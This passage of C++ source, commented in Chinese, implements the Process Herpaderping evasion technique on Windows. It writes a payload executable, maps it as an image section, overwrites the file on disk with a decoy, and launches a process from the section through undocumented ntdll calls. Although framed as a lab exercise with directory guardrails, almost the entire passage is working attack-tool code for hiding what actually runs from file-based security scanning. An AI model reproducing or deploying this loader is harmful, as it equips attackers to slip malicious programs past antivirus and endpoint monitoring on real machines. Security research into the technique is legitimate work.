        if (s_[p_] == '-' || (s_[p_] >= '0' && s_[p_] <= '9')) {
            if (s_[p_] == '-') ++p_;
            if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
            while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
            if (p_ < s_.size() && s_[p_] == '.') {
                ++p_; if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
                while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
            }
            if (p_ < s_.size() && (s_[p_] == 'e' || s_[p_] == 'E')) {
                ++p_; if (p_ < s_.size() && (s_[p_] == '+' || s_[p_] == '-')) ++p_;
                if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
                while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
            }
            return true;
        }
        const char* lits[] = {"true", "false", "null"};
        for (const char* lit : lits) { size_t n = std::strlen(lit); if (s_.compare(p_, n, lit) == 0) { p_ += n; return true; } }
        return false;
    }
    const std::string& s_; size_t p_ = 0;
};
// ---------- 配置合并（D02 第 3 节：命令行 > 环境变量 > JSON > 编译宏） ----------
struct Options {
    std::string payload = CSKF_PAYLOAD_PE_DEFAULT, decoy = CSKF_DECOY_FILE_DEFAULT;
    std::string log = CSKF_LOG_LEVEL_DEFAULT, config = CSKF_CONFIG_DEFAULT;
    unsigned int wait_ms = 5000;
    bool payload_set = false, decoy_set = false, log_set = false, config_explicit = false, selftest = false, help = false;
};
const char* env_nonempty(const char* name) { const char* v = std::getenv(name); return (v && *v) ? v : nullptr; }
bool read_config(const std::string& path, JsonDoc& doc, int& ec, std::string& err) {
    std::ifstream in(path, std::ios::binary);
    if (!in) { ec = 1; err = "E_ARG: explicit config file missing or unreadable"; return false; }
    std::vector<char> raw((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    if (raw.empty() || raw.size() > kMaxConfigBytes) { ec = 3; err = "E_JSON: empty or >1 MiB"; return false; }
    if (raw.size() >= 3 && static_cast<unsigned char>(raw[0]) == 0xEF &&
        static_cast<unsigned char>(raw[1]) == 0xBB && static_cast<unsigned char>(raw[2]) == 0xBF) {
        ec = 3; err = "E_JSON: UTF-8 BOM not allowed"; return false; }
    std::string text(raw.begin(), raw.end()); std::wstring probe;
    if (!utf8_to_wide(text, probe)) { ec = 3; err = "E_JSON: invalid UTF-8"; return false; }
    doc = JsonParser(text).parse();
    if (doc.bad || doc.dup) { ec = 3; err = std::string("E_JSON: ") + (doc.dup ? "duplicate key" : doc.why.c_str()); return false; }
    return true;
}
bool parse_cli(int argc, char** argv, Options& o, std::string& err) {
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        auto need = [&](std::string& dst) -> bool {
            if (i + 1 >= argc) { err = "E_ARG: missing value for " + a; return false; }
            dst = argv[++i]; return true;
        };
        if (a == "--help") o.help = true;
        else if (a == "--selftest") o.selftest = true;
        else if (a == "--payload") { if (!need(o.payload)) return false; o.payload_set = true; }
        else if (a == "--decoy") { if (!need(o.decoy)) return false; o.decoy_set = true; }
        else if (a == "--log-level") { if (!need(o.log)) return false; o.log_set = true; }
        else if (a == "--config") { if (!need(o.config)) return false; o.config_explicit = true; }
        else if (a == "--wait-ms") {
            std::string v; if (!need(v)) return false;
            unsigned long n = std::strtoul(v.c_str(), nullptr, 10);
            if (v.empty() || v.size() > 10 || v.find_first_not_of("0123456789") != std::string::npos ||
                n < 100 || n > 600000) { err = "E_ARG: --wait-ms must be 100..600000"; return false; }
            o.wait_ms = static_cast<unsigned int>(n);
        } else { err = "E_ARG: unknown argument " + a; return false; }
    }
    return true;
}
int merge_config(int argc, char** argv, Options& o, std::string& err) {
    if (!parse_cli(argc, argv, o, err)) return 1;
    if (o.help) return 0;
    if (!o.config_explicit && env_nonempty("CSKF_CONFIG")) { o.config = env_nonempty("CSKF_CONFIG"); o.config_explicit = true; }
    JsonDoc doc;
    if (o.config_explicit) { int ec = 0; if (!read_config(o.config, doc, ec, err)) return ec; }
    else if (std::ifstream(o.config, std::ios::binary).good()) { int ec = 0; if (!read_config(o.config, doc, ec, err)) return ec; }
    int unknown = 0;
    const char* known[] = {"payload_pe", "decoy_file", "log_level"};
    for (const auto& kv : doc.f) {
        bool ok = false; for (const char* k : known) if (kv.first == k) { ok = true; break; }
        if (!ok) ++unknown;
    }
    if (unknown) emit_log("WARN", "config.unknown", 0, "config: " + std::to_string(unknown) + " unknown field(s) ignored");
    // 命令行已是最高优先级；环境变量高于 JSON；宏默认值不算显式配置。
    auto pick = [&](const char* field, const char* env, std::string& dst, bool& set) -> int {
        if (set) return 0;
        auto it = doc.f.find(field);
        if (it != doc.f.end()) {
            if (!it->second.str) { err = std::string("E_VERIFY: JSON field ") + field + " must be a string"; return 3; }
            dst = it->second.text; set = true;
        }
        if (const char* v = env_nonempty(env)) { dst = v; set = true; }
        return 0;
    };
    int ec = pick("payload_pe", "CSKF_PAYLOAD_PE", o.payload, o.payload_set);
    if (!ec) ec = pick("decoy_file", "CSKF_DECOY_FILE", o.decoy, o.decoy_set);
    if (!ec) ec = pick("log_level", "CSKF_LOG_LEVEL", o.log, o.log_set);
    if (ec) return ec;
    if (!o.payload_set || !o.decoy_set) { err = "E_ARG: payload_pe and decoy_file must be provided via CLI/env/JSON"; return 1; }
    std::wstring w1, w2;
    if (o.payload.empty() || o.decoy.empty() || o.payload.size() > kMaxPathChars ||
        o.decoy.size() > kMaxPathChars || !utf8_to_wide(o.payload, w1) ||
        !utf8_to_wide(o.decoy, w2) || !_wcsicmp(w1.c_str(), w2.c_str())) {
        err = "E_ARG: invalid payload_pe/decoy_file (1..260 UTF-8 chars, distinct)"; return 1; }
    if (level_value(o.log.c_str()) < 0) { err = "E_ARG: invalid log_level"; return 1; }
    g_log_level = level_value(o.log.c_str()); return 0;
}
// ---------- 文件读取、校验与本地摘要 ----------
uint16_t rd16(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint16_t>(b[o]) | (static_cast<uint16_t>(b[o + 1]) << 8); }
uint32_t rd32(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint32_t>(rd16(b, o)) | (static_cast<uint32_t>(rd16(b, o + 2)) << 16); }
uint64_t rd64(const std::vector<uint8_t>& b, size_t o) { return static_cast<uint64_t>(rd32(b, o)) | (static_cast<uint64_t>(rd32(b, o + 4)) << 32); }
uint64_t align_up(uint64_t v, uint64_t a) { return a ? ((v + a - 1) / a) * a : v; }
bool is_pow2(uint64_t v) { return v != 0 && (v & (v - 1)) == 0; }
// FNV-1a 64：只用于本地覆写前后逐字节一致性比对，不作为安全摘要或签名证据。
uint64_t fnv1a(const std::vector<uint8_t>& b) {
    uint64_t h = 14695981039346656037ULL; for (uint8_t c : b) { h ^= c; h *= 1099511628211ULL; } return h;
}
std::string head_hex(const std::vector<uint8_t>& b, size_t n = 8) {
    char buf[3]; std::string o;
    for (size_t i = 0; i < std::min(n, b.size()); ++i) { std::snprintf(buf, sizeof(buf), "%02x", static_cast<unsigned>(b[i])); o += buf; }
    return o;
}
bool load_file(const std::wstring& path, std::vector<uint8_t>& out, DWORD& e) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { e = GetLastError(); return false; }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart <= 0 || static_cast<uint64_t>(sz.QuadPart) > kMaxFileBytes) {
        e = ERROR_FILE_INVALID; CloseHandle(h); return false; }
    out.resize(static_cast<size_t>(sz.QuadPart)); DWORD got = 0;
    BOOL ok = ReadFile(h, out.data(), static_cast<DWORD>(out.size()), &got, nullptr);
    e = ok ? 0 : GetLastError(); CloseHandle(h);
    if (!ok || got != out.size()) { e = ERROR_READ_FAULT; return false; }
    return true;
}
bool write_all(HANDLE h, const std::vector<uint8_t>& data, DWORD& e) {
    size_t off = 0;
    while (off < data.size()) {
        // 单次写入不超过 16 MiB，避免 DWORD 转换溢出，并显式处理短写。
        DWORD chunk = static_cast<DWORD>(std::min<size_t>(data.size() - off, 16ULL * 1024 * 1024)), got = 0;
        if (!WriteFile(h, data.data() + off, chunk, &got, nullptr)) { e = GetLastError(); return false; }
        if (got == 0 || got > chunk) { e = ERROR_WRITE_FAULT; return false; }
        off += got;
    }
    e = 0; return true;
}
// ---------- PE32+ 头校验（只读，不执行） ----------
struct PeInfo {
    uint64_t image_base = 0;
    uint32_t size_of_image = 0, size_of_headers = 0, entry_rva = 0;
    uint32_t sec_align = 0, file_align = 0;
    uint16_t subsystem = 0, characteristics = 0, num_sections = 0;
    size_t sec_off = 0;
    uint32_t import_rva = 0, import_size = 0, delay_rva = 0, clr_rva = 0;
};
// PE32+ 可选头偏移：Magic +0、Entry +0x10、ImageBase +0x18、SectionAlign +0x20、
// FileAlign +0x24、SizeOfImage +0x38、SizeOfHeaders +0x3C、Subsystem +0x44、
// NumberOfRvaAndSizes +0x6C、DataDirectory[16] +0x70。
bool parse_pe64(const std::vector<uint8_t>& b, PeInfo& p, std::string& err) {
    if (b.size() < 0x40 || rd16(b, 0) != 0x5A4D) { err = "missing DOS MZ"; return false; }
    uint32_t lfanew = rd32(b, 0x3C);
    if (lfanew < 0x40 || lfanew > 0x1000000 || static_cast<uint64_t>(lfanew) + 136 > b.size()) {
        err = "invalid e_lfanew or truncated NT headers"; return false;
    }
    size_t nt = lfanew;
    if (rd32(b, nt) != 0x00004550) { err = "missing PE\\0\\0"; return false; }
    uint16_t machine = rd16(b, nt + 4), opt_size = rd16(b, nt + 20);
    p.num_sections = rd16(b, nt + 6); p.characteristics = rd16(b, nt + 22);
    if (machine != IMAGE_FILE_MACHINE_AMD64 || p.num_sections == 0 || p.num_sections > 96 ||
        opt_size != 0xF0 || !(p.characteristics & IMAGE_FILE_EXECUTABLE_IMAGE) ||
        (p.characteristics & IMAGE_FILE_DLL)) {
        err = "not an AMD64 PE32+ non-DLL executable, or invalid section count"; return false; }
    size_t opt = nt + 24; // COFF 头 20 字节
    if (opt + opt_size > b.size()) { err = "truncated optional header"; return false; }
    if (rd16(b, opt) != IMAGE_NT_OPTIONAL_HDR64_MAGIC) { err = "optional magic != 0x20B"; return false; }
    p.entry_rva = rd32(b, opt + 0x10); p.image_base = rd64(b, opt + 0x18);
    p.sec_align = rd32(b, opt + 0x20); p.file_align = rd32(b, opt + 0x24);
    p.size_of_image = rd32(b, opt + 0x38); p.size_of_headers = rd32(b, opt + 0x3C);
    p.subsystem = rd16(b, opt + 0x44);
    // 首选基址须落在用户态低半区，避免把系统 DLL 区当作自备测试 PE。
    if (p.image_base < 0x10000ULL || p.image_base > 0x00007FFF0000ULL) { err = "implausible ImageBase"; return false; }
    if (rd32(b, opt + 0x6C) < 16) { err = "NumberOfRvaAndSizes < 16"; return false; }
    if (p.sec_align < 0x1000 || !is_pow2(p.sec_align) || p.file_align < 0x200 ||
        p.file_align > 0x10000 || !is_pow2(p.file_align) || p.sec_align < p.file_align ||
        p.size_of_image < 0x1000 || p.size_of_image > kMaxFileBytes ||
        (p.size_of_image % p.sec_align) != 0 || p.size_of_image < p.size_of_headers ||
        p.entry_rva == 0 || p.entry_rva >= p.size_of_image ||
        (p.subsystem != IMAGE_SUBSYSTEM_WINDOWS_CUI && p.subsystem != IMAGE_SUBSYSTEM_WINDOWS_GUI)) {
        err = "implausible SizeOfImage/alignment/entry/subsystem"; return false; }
    p.sec_off = opt + opt_size;
    uint64_t hdr_end = static_cast<uint64_t>(p.sec_off) + static_cast<uint64_t>(p.num_sections) * 40;
    if (p.size_of_headers < hdr_end || p.size_of_headers > p.size_of_image ||
        p.size_of_headers > b.size()) { err = "implausible SizeOfHeaders"; return false; }
    auto dir_rva = [&](size_t i) { return rd32(b, opt + 0x70 + i * 8); };
    auto dir_sz = [&](size_t i) { return rd32(b, opt + 0x70 + i * 8 + 4); };
    p.import_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_IMPORT); p.import_size = dir_sz(IMAGE_DIRECTORY_ENTRY_IMPORT);
    p.delay_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT); p.clr_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR);
    // 由 Section 创建进程并直接跳入口，用户态加载器不会解析导入或重定位，故拒绝有导入/CLR 的 PE。
    if (p.import_rva || p.import_size || p.delay_rva || p.clr_rva) {
        err = "payload has imports/delay imports/CLR header; use a minimal PE without external imports"; return false; }
    for (size_t i = 0; i < p.num_sections; ++i) {
        IMAGE_SECTION_HEADER sh{};
        std::memcpy(&sh, b.data() + p.sec_off + i * 40, sizeof(sh)); // 按值拷贝，避免未对齐访问
        uint64_t span = align_up(std::max<uint64_t>(sh.VirtualSize, sh.SizeOfRawData), p.sec_align);
        if (sh.VirtualAddress < p.size_of_headers || (sh.VirtualAddress % p.sec_align) != 0 ||
            span == 0 || static_cast<uint64_t>(sh.VirtualAddress) + span > p.size_of_image ||
            (sh.SizeOfRawData > 0 && ((sh.PointerToRawData % p.file_align) != 0 ||
             static_cast<uint64_t>(sh.PointerToRawData) + sh.SizeOfRawData > b.size()))) {
            err = "section RVA/file offset out of bounds"; return false;
        }
    }
    return true;
}
bool validate_decoy(const std::vector<uint8_t>& b, std::string& err) {
    if (b.empty() || b.size() > kMaxFileBytes) { err = "decoy size out of range (1 B..64 MiB)"; return false; }
    if (b.size() >= 2 && b[0] == 'M' && b[1] == 'Z') { err = "decoy starts with MZ; use a non-PE file"; return false; }
    return true;
}
// 护栏：拒绝系统目录与 Program Files 下的文件，确保操作对象只是自备靶场文件。
bool in_protected_dir(const std::wstring& path) {
    wchar_t d[MAX_PATH + 1]{};
    auto under = [&](const std::wstring& root) {
        return !root.empty() && !_wcsnicmp(path.c_str(), root.c_str(), root.size()) &&
               (path.size() == root.size() || path[root.size()] == L'\\');
    };
    DWORD n = GetWindowsDirectoryW(d, MAX_PATH); if (n > 0 && n < MAX_PATH && under(d)) return true;
    n = GetSystemDirectoryW(d, MAX_PATH); if (n > 0 && n < MAX_PATH && under(d)) return true;
    const wchar_t* vars[] = {L"ProgramFiles", L"ProgramFiles(x86)"};
    for (const wchar_t* var : vars) { DWORD len = GetEnvironmentVariableW(var, d, MAX_PATH); if (len > 0 && len < MAX_PATH && under(d)) return true; }
    return false;
}
// 由 <PAYLOAD_PE> 派生同目录临时副本路径；CREATE_NEW 拒绝覆盖既有文件，原 PE 只读不改。
bool make_target_path(const std::wstring& payload, std::wstring& target) {
    target = payload + L".herp.tmp";
    if (target.size() > kMaxPathChars) return false;
    DWORD attr = GetFileAttributesW(target.c_str());
    return attr == INVALID_FILE_ATTRIBUTES && GetLastError() == ERROR_FILE_NOT_FOUND;
}
bool resolve_nt(NtApi& a) {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll"); if (!ntdll) return false;
    a.create_section = reinterpret_cast<FnCreateSection>(GetProcAddress(ntdll, "NtCreateSection"));
    a.query_section = reinterpret_cast<FnQuerySection>(GetProcAddress(ntdll, "NtQuerySection"));
    a.create_process_ex = reinterpret_cast<FnCreateProcessEx>(GetProcAddress(ntdll, "NtCreateProcessEx"));
    a.query = reinterpret_cast<FnQueryInfo>(GetProcAddress(ntdll, "NtQueryInformationProcess"));
    a.read = reinterpret_cast<FnReadMem>(GetProcAddress(ntdll, "NtReadVirtualMemory"));
    a.write = reinterpret_cast<FnWriteMem>(GetProcAddress(ntdll, "NtWriteVirtualMemory"));
    a.alloc = reinterpret_cast<FnAllocMem>(GetProcAddress(ntdll, "NtAllocateVirtualMemory"));
    a.free = reinterpret_cast<FnFreeMem>(GetProcAddress(ntdll, "NtFreeVirtualMemory"));
    a.create_thread_ex = reinterpret_cast<FnCreateThreadEx>(GetProcAddress(ntdll, "NtCreateThreadEx"));
    return a.create_section && a.query_section && a.create_process_ex && a.query && a.read &&
           a.write && a.alloc && a.free && a.create_thread_ex;
}
// ---------- RAII 句柄与残留文件清理 ----------
struct HandleCloser {
    HANDLE h = nullptr;
    explicit HandleCloser(HANDLE v = nullptr) : h(v) {}
    ~HandleCloser() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); }
    HandleCloser(const HandleCloser&) = delete; HandleCloser& operator=(const HandleCloser&) = delete;
    void reset(HANDLE v = nullptr) { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); h = v; }
    HANDLE get() const { return h; }
};
// 声明早于句柄守卫，析构晚于句柄关闭，保证删除临时文件时无句柄占用。
struct TargetCleanup { std::wstring path; ~TargetCleanup() { if (!path.empty()) DeleteFileW(path.c_str()); } };
struct ParamsGuard {
    HANDLE proc = nullptr; PVOID ptr = nullptr; FnFreeMem free_fn = nullptr;
    ~ParamsGuard() { if (proc && ptr && free_fn) { SIZE_T sz = 0; free_fn(proc, &ptr, &sz, MEM_RELEASE); } }
};
int run_selftest(const Options& o, const std::wstring& pw, const std::wstring& dw) {
    emit_log("INFO", "selftest.begin", 0, "offline self-test started; no file written and no NT API called");
    std::vector<uint8_t> pb, db; DWORD e = 0; PeInfo p; std::string err;
    if (!load_file(pw, pb, e)) return 1;
    if (!parse_pe64(pb, p, err)) { emit_log("ERROR", "selftest.log", 3, "payload PE check failed", err_code("E_VERIFY", err)); return 3; }
    if (!load_file(dw, db, e)) return 1;
    if (!validate_decoy(db, err)) { emit_log("ERROR", "selftest.log", 3, "decoy check failed", err_code("E_VERIFY", err)); return 3; }
    emit_log("INFO", "selftest.log", 0, "log line format ok", "", 92);
    emit_log("INFO", "selftest.ok", 0, "config, payload PE and decoy verified: payload=" + o.payload +
             " decoy=" + o.decoy + " decoy_head=" + head_hex(db) + " decoy_bytes=" + std::to_string(db.size()));
    return 0;
}
int run_herpaderp(const Options& o, const std::wstring& pw, const std::wstring& dw) {
    auto fail = [](int rc, const char* ev, const std::string& msg, const char* code) -> int {
        emit_log("ERROR", ev, rc, msg, err_code(code, msg)); return rc;
    };
    if (in_protected_dir(pw) || in_protected_dir(dw))
        return fail(1, "fatal", "E_ARG: payload_pe/decoy_file must be self-provided lab files outside system directories", "E_ARG");
    // 两份输入文件的校验：PE 头完整性 + 诱饵非 PE、大小与首字节前缀。
    std::vector<uint8_t> payload_bytes, decoy_bytes; DWORD e = 0; std::string err; PeInfo pp;
    if (!load_file(pw, payload_bytes, e)) return fail(1, "fatal", "payload_pe not readable: " + win_err(e), "E_NOT_FOUND");
    if (!load_file(dw, decoy_bytes, e)) return fail(1, "fatal", "decoy_file not readable: " + win_err(e), "E_NOT_FOUND");
    if (!parse_pe64(payload_bytes, pp, err)) return fail(3, "fatal", "payload_pe invalid: " + err, "E_VERIFY");
    if (!validate_decoy(decoy_bytes, err)) return fail(3, "fatal", "decoy_file invalid: " + err, "E_VERIFY");
    const uint64_t decoy_sum = fnv1a(decoy_bytes);
    emit_log("INFO", "pe.payload", 0, "PE32+ AMD64 verified: size_of_image=" + hex64(pp.size_of_image) +
             " sections=" + std::to_string(pp.num_sections) + " entry_rva=" + hex64(pp.entry_rva) +
             " preferred_base=" + hex64(pp.image_base), "", static_cast<long long>(payload_bytes.size()));
    emit_log("INFO", "decoy.checked", 0, "decoy non-PE verified: head_hex=" + head_hex(decoy_bytes) +
             " fnv1a=" + hex64(decoy_sum) +
             (decoy_bytes.size() == payload_bytes.size() ? " (same length as payload; size-based detection weakened)" : ""),
             "", static_cast<long long>(decoy_bytes.size()));
    // 派生瞬时映像文件路径；原 <PAYLOAD_PE> 只读不改。
    std::wstring target;
    if (!make_target_path(pw, target) || in_protected_dir(target))
        return fail(1, "fatal", "E_ARG: derived target path invalid or already exists; delete leftover .herp.tmp after review", "E_ARG");
    TargetCleanup cleanup; cleanup.path = target;
    NtApi api;
    if (!resolve_nt(api)) return fail(2, "fatal", "failed to resolve ntdll exports", "E_INTERNAL");
    emit_log("INFO", "api.resolved", 0, "ntdll NT API exports resolved");
    // 步骤 1：创建临时文件并写入完整 PE。FILE_SHARE_READ 只允许并发读，为下一步重开留条件。
    HandleCloser hFile(CreateFileW(target.c_str(), GENERIC_READ | GENERIC_WRITE | DELETE,
                                   FILE_SHARE_READ, nullptr, CREATE_NEW, FILE_ATTRIBUTE_NORMAL, nullptr));
    if (hFile.get() == INVALID_HANDLE_VALUE) {
        e = GetLastError(); cleanup.path.clear();
        bool perm = (e == ERROR_ACCESS_DENIED);
        return fail(perm ? 4 : 2, "pe.written", "CreateFileW(CREATE_NEW) failed: " + win_err(e),
                    perm ? "E_PERM" : "E_INTERNAL");
    }
    if (!write_all(hFile.get(), payload_bytes, e) || !FlushFileBuffers(hFile.get())) {
        e = e ? e : GetLastError();
        return fail(2, "pe.written", "payload write or flush failed: " + win_err(e), "E_INTERNAL");
    }
    emit_log("INFO", "pe.written", 0, "payload PE written and flushed to transient target",
             "", static_cast<long long>(payload_bytes.size()));
    // 步骤 2：以 SEC_IMAGE(0x01000000) 建立映像 Section；要求句柄可读且内容为合法 PE。
    // 失败常见 STATUS_INVALID_IMAGE_FORMAT(0xC000007B)、STATUS_ACCESS_DENIED(0xC0000022)。
    HANDLE rawSection = nullptr;
    NTSTATUS st = api.create_section(&rawSection, SECTION_ALL_ACCESS, nullptr, nullptr,
                                     PAGE_READONLY, SEC_IMAGE, hFile.get());
    if (st != kOk) {
        int rc = nt_rc(st);
        return fail(rc, "section.created", "NtCreateSection(SEC_IMAGE) failed: " + nt_err(st) +
                    (st == kInvalidImageFormat ? " (STATUS_INVALID_IMAGE_FORMAT)" : ""), rc == 4 ? "E_PERM" : "E_INTERNAL");
    }
    HandleCloser hSection(rawSection);
    // NtQuerySection(SectionImageInformation=1)：仅依赖偏移 +0x00 的 TransferAddress（入口 RVA）；
    // 128 字节缓冲覆盖不同 Windows 版本的 SECTION_IMAGE_INFORMATION 长度，不足返回 0xC0000004。
    alignas(8) uint8_t sec_info[128]{}; SIZE_T sec_ret = 0; uint32_t transfer_rva = 0;
    st = api.query_section(hSection.get(), kSectionImageInformation, sec_info, sizeof(sec_info), &sec_ret);
    if (st == kOk && sec_ret >= sizeof(PVOID)) {
        uintptr_t tr = 0; std::memcpy(&tr, sec_info, sizeof(tr));
        transfer_rva = static_cast<uint32_t>(tr & 0xFFFFFFFFULL);
    }
    if (st != kOk || transfer_rva != pp.entry_rva) {
        int rc = (st == kInfoLenMismatch || st == kInvalidParam) ? 3 : 2;
        return fail(rc, "section.created", "NtQuerySection or TransferAddress mismatch: " + nt_err(st) +
                    " transfer=" + hex64(transfer_rva) + " expected=" + hex64(pp.entry_rva), rc == 3 ? "E_VERIFY" : "E_INTERNAL");
    }
    emit_log("INFO", "section.created", 0, "SEC_IMAGE section created: transfer_rva=" + hex64(transfer_rva));
    // 步骤 3：关闭首次文件句柄。Section 仍持有底层文件对象引用，关闭句柄是随后重开覆写的前提；
    // 若保留仅允许 FILE_SHARE_READ 的写句柄，重开必然报 ERROR_SHARING_VIOLATION(32)。
    hFile.reset();
    emit_log("INFO", "file.closed", 0, "initial write handle closed; section reference retained");
    // 步骤 4：以 FILE_SHARE_READ|WRITE|DELETE 重开并覆写为诱饵。TRUNCATE_EXISTING 先置长度 0
    // 并更新时间戳（关联 Sysmon 11/2）。若 NTFS 报 ERROR_USER_MAPPED_FILE(1224)，说明活动映像页
    // 或过滤驱动阻止原地覆写；本卡按确定性失败清理，不静默留下半覆写文件。
    HandleCloser hOver(CreateFileW(target.c_str(), GENERIC_WRITE,
                                   FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                   nullptr, TRUNCATE_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr));
    if (hOver.get() == INVALID_HANDLE_VALUE) {
        e = GetLastError(); bool perm = (e == ERROR_ACCESS_DENIED || e == ERROR_SHARING_VIOLATION);
        return fail(perm ? 4 : 2, "decoy.overwritten", "reopen target for overwrite failed: " + win_err(e),
                    perm ? "E_PERM" : "E_INTERNAL");
    }
    if (!write_all(hOver.get(), decoy_bytes, e) || !FlushFileBuffers(hOver.get())) {
        e = e ? e : GetLastError();
        return fail(2, "decoy.overwritten", "decoy overwrite failed: " + win_err(e) +
                    (e == kErrorUserMappedFile ? " (ERROR_USER_MAPPED_FILE: image section/cache timing; see card notes)" : ""), "E_INTERNAL");
    }
    hOver.reset();
    emit_log("INFO", "decoy.overwritten", 0, "target overwritten with decoy and flushed", "", static_cast<long long>(decoy_bytes.size()));
    // 回读核对磁盘内容确为诱饵，避免短写或缓存异常造成错误判断。
    HandleCloser hCheck(CreateFileW(target.c_str(), GENERIC_READ,
                                    FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                    nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr));
    std::vector<uint8_t> disk_bytes;
    if (hCheck.get() == INVALID_HANDLE_VALUE || !load_file(target, disk_bytes, e) ||
        disk_bytes.size() != decoy_bytes.size() || fnv1a(disk_bytes) != decoy_sum)
        return fail(3, "decoy.verified", "on-disk decoy verification failed: " + win_err(e), "E_VERIFY");
    hCheck.reset();
    emit_log("INFO", "decoy.verified", 0, "on-disk bytes match decoy: fnv1a=" + hex64(decoy_sum), "", static_cast<long long>(disk_bytes.size()));
    // 步骤 5：由 Section 创建进程（9 参数）。Flags=0、InheritObjectTable=FALSE，
    // ParentProcess=GetCurrentProcess()（伪句柄 -1），SectionHandle=hSection；不走 Win32 CreateProcessW。
    HANDLE rawProc = nullptr;
    st = api.create_process_ex(&rawProc, PROCESS_ALL_ACCESS, nullptr, GetCurrentProcess(),
                               0, hSection.get(), nullptr, nullptr, FALSE);
    if (st != kOk) { int rc = nt_rc(st); return fail(rc, "process.created", "NtCreateProcessEx(Section) failed: " +
        nt_err(st), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
    HandleCloser hProcess(rawProc);
    emit_log("INFO", "process.created", 0, "NtCreateProcessEx(Section) ok: ntstatus=0x0");
    // 步骤 6：读取子进程 PEB，确认内核从 Section 映射的基址与 PE 首选 ImageBase 一致。
    MyPbi pbi{}; ULONG pbi_ret = 0;
    st = api.query(hProcess.get(), kProcessBasicInformation, &pbi, sizeof(pbi), &pbi_ret);
    if (st != kOk || pbi_ret != sizeof(pbi) || !pbi.PebBaseAddress) {
        int rc = nt_rc(st); return fail(rc, "peb.read", "NtQueryInformationProcess failed: " + nt_err(st), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
    PVOID remote_base = nullptr; SIZE_T got = 0;
    PVOID ib_field = static_cast<BYTE*>(pbi.PebBaseAddress) + kPebImageBaseOffsetX64;
    st = api.read(hProcess.get(), ib_field, &remote_base, sizeof(remote_base), &got);
    if (st != kOk || got != sizeof(remote_base) || !remote_base) {
        int rc = nt_rc(st); return fail(rc, "peb.read", "NtReadVirtualMemory(PEB+0x10) failed: " + nt_err(st), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
    const uint64_t image_base = reinterpret_cast<uint64_t>(remote_base);
    if (image_base != pp.image_base) // 不做跨基址重定位，基址不符直接拒绝
        return fail(3, "peb.read", "section mapped at unexpected base: " + hex64(image_base) +
                    " expected=" + hex64(pp.image_base) + " (no relocation applied)", "E_VERIFY");
    emit_log("INFO", "peb.read", 0, "PEB ImageBaseAddress matches preferred base: base=" + hex64(image_base));
    // 步骤 7：构造最小 RTL_USER_PROCESS_PARAMETERS；字符串紧接 0x390 字节结构放在同一远程块，
    // 避免多次远程分配产生悬空指针。Environment 留空，要求测试 PE 不依赖环境变量。
    std::wstring cmd = L"\"" + target + L"\"";
    size_t slash = target.find_last_of(L"\\/");
    std::wstring dir = (slash == std::wstring::npos) ? L"." : target.substr(0, slash);
    auto wbytes = [](const std::wstring& s) { return (s.size() + 1) * sizeof(wchar_t); };
    const size_t total = kParamsSize + wbytes(target) + wbytes(cmd) + wbytes(dir);
    struct alignas(8) ParamBlock { uint8_t b[kParamsSize + 4096]; }; // 260 字符路径下足够
    ParamBlock local{};
    if (total > sizeof(local.b)) return fail(1, "params.ready", "E_ARG: constructed parameters exceed local buffer", "E_ARG");
    MyProcParams* pp_ptr = reinterpret_cast<MyProcParams*>(local.b);
    pp_ptr->MaximumLength = static_cast<ULONG>(kParamsSize); pp_ptr->Length = static_cast<ULONG>(kParamsSize);
    pp_ptr->Flags = 0x00000001; // RTL_USER_PROC_PARAMS_NORMALIZED
    pp_ptr->Environment = nullptr;
    size_t off = kParamsSize;
    auto put_str = [&](UNICODE_STRING& us, const std::wstring& s) {
        std::memcpy(local.b + off, s.c_str(), wbytes(s));
        us.Length = static_cast<USHORT>(s.size() * sizeof(wchar_t));
        us.MaximumLength = static_cast<USHORT>(wbytes(s));
        us.Buffer = reinterpret_cast<PWSTR>(off); // 先填块内偏移，远程分配后加基址
        off += wbytes(s);
    };
    put_str(pp_ptr->CurrentDirectoryPath, dir); put_str(pp_ptr->ImagePathName, target); put_str(pp_ptr->CommandLine, cmd);
    UNICODE_STRING* strs[] = {&pp_ptr->CurrentDirectoryPath, &pp_ptr->ImagePathName, &pp_ptr->CommandLine};
    PVOID remote_params = nullptr; SIZE_T region = total;
    st = api.alloc(hProcess.get(), &remote_params, 0, &region, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (st != kOk || !remote_params) {
        int rc = nt_rc(st); return fail(rc, "params.ready", "NtAllocateVirtualMemory(params) failed: " + nt_err(st), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
    ParamsGuard params_guard; params_guard.proc = hProcess.get();
    params_guard.ptr = remote_params; params_guard.free_fn = api.free;
    for (UNICODE_STRING* us : strs) // 块内偏移 → 子进程绝对地址
